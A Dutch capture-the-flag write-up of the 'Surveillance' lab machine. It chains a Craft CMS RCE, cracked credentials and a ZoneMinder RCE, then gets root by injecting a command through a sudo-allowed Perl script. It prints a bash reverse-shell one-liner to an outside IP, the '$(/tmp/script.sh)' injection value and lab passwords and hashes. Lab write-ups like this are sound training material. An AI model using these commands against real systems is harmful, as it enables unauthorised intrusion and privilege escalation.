#import "/template.typ": article

#document(
  "/writeups/surveillance.html",
  title: "Surveillance",
  date: datetime(year: 2023, month: 12, day: 23),
  keywords: ("linux", "easy"),
)[
  #show: article

  Op het eerste gezicht een relatief standaard company page. Met fuzzing kom ik
  wel een `/admin` pagina tegen en hier lijkt zo te zien `craftcms` te draaien.
  Het gaat dan om versie `4.4.14` en hier zit een RCE exploit in,
  #link("https://nvd.nist.gov/vuln/detail/CVE-2023-41892")[CVE-2023-41892]

  Met een pocje gevonden op #link(
    "https://gist.github.com/gmh5225/8fad5f02c2cf0334249614eb80cbf4ce",
  )[gist.github] krijg ik een shell terug.

  #quote[
    Hier wel een kleine aanpassing moeten maken aan het script, het wegschrijven
    van de data moest naar de `cpresources` folder gedaan worden.
  ]

  = Foothold

  Rondkijkend vanuit de revshell vind ik een `.env` bestand met daarin het
  volgende:

  ```
  www-data@surveillance:~/html/craft$ cat .env
  # Database connection settings
  CRAFT_DB_DRIVER=mysql
  CRAFT_DB_SERVER=127.0.0.1
  CRAFT_DB_PORT=3306
  CRAFT_DB_DATABASE=craftdb
  CRAFT_DB_USER=craftuser
  CRAFT_DB_PASSWORD=CraftCMSPassword2023!
  ```

  Hiermee is het dus mogelijk om te verbinden met de database en dus ook het
  uitlezen van de users/password hashes.

  ```
  | username | fullname  | password hash
  | admin    | Matthew B | `$2y$13$FoVGcLXXNe81B6x9bKry9OzGSSIYL7/ObcmQ0CXtgw.EpuNcx8tGe`
  ```

  Met hashcat kreeg ik deze password hash niet gekraakt. Verder rondkijkend op
  de server vind ik een backup bestand met daarin een andere password hash.
  Namelijk: `39ed84b22ddc63ab3725a1820aaa7f73a8f3f10d0848123562c9f35c675770ec`.
  Deze in hashcat zetten geeft wel resultaat en hiermee vind ik wachtwoord:
  `starcraft122490`.

  Met dit wachtwoord en de username `matthew` heb ik uiteindelijk SSH toegang.

  = PrivEsc

  Op de server vind ik via `netstat` dat poort `8080` open staat maar alleen
  lokaal te benaderen is. Met SSH een port forward ingesteld zodat ik erbij kan:

  ```bash
  ssh -L 8080:127.0.0.1:8080 matthew@surveillance.htb
  ```

  Dit lijkt te gaan om `zoneminder` versie 1.36.32, welke vatbaar is voor een
  RCE exploit. Dit gaat om CVE-2023-26035 en hier is een #link(
    "https://github.com/heapbytes/CVE-2023-26035",
  )[POC voor].

  Als ik dit als volgt uit voer krijg ik een revshell terug

  ```bash
  python poc.py \
    --target http://localhost:8080/ \
    --cmd 'bash -c "bash -i >& /dev/tcp/10.10.14.38/9001 0>&1"'
  ```

  Dit user van de revshell is `zoneminder` en deze gebruiker mag met sudo een
  command uitvoeren zonder credentials:

  ```
  $ whoami
  zoneminder

  $ sudo -l
  Matching Defaults entries for zoneminder on surveillance:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
      use_pty

  User zoneminder may run the following commands on surveillance:
      (ALL : ALL) NOPASSWD: /usr/bin/zm[a-zA-Z]*.pl *
  ```

  De regex hier matched de volgende bestanden in de `/usr/bin` folder:

  ```
  $ ls /usr/bin/zm[a-zA-Z]*.pl
  /usr/bin/zmaudit.pl
  /usr/bin/zmcamtool.pl
  /usr/bin/zmcontrol.pl
  /usr/bin/zmdc.pl
  /usr/bin/zmfilter.pl
  /usr/bin/zmonvif-probe.pl
  /usr/bin/zmonvif-trigger.pl
  /usr/bin/zmpkg.pl
  /usr/bin/zmrecover.pl
  /usr/bin/zmstats.pl
  /usr/bin/zmsystemctl.pl
  /usr/bin/zmtelemetry.pl
  /usr/bin/zmtrack.pl
  /usr/bin/zmtrigger.pl
  /usr/bin/zmupdate.pl
  /usr/bin/zmvideo.pl
  /usr/bin/zmwatch.pl
  /usr/bin/zmx10.pl
  ```

  == zmupdate.pl

  Rondkijkend in deze bestanden kom ik `zmupdate.pl` tegen welke willekeurige
  commands kan uitvoeren. Het gaat dan om het volgende stukje code:

  ```Perl
  if $Config{ZM_DB_HOST};
    my $command = 'mysql';
    if ($super) {
      $command .= ' --defaults-file=/etc/mysql/debian.cnf';
    } elsif ($dbUser) {
      $command .= ' -u'.$dbUser;
      $command .= ' -p\''.$dbPass.'\'' if $dbPass;
    }
  ```

  Ergo, als ik het `--user` argument zet met `--user '$(/tmp/script.sh)'` dan
  ziet het uiteindelijke command er zo uit:
  `mysql -u $(/tmp/script.sh) -p '...'`, dit draait dan het script in tmp en als
  ik daar dan een reverse shell in zet of een call naar `/bin/bash` heb ik een
  root shell te pakken.
]
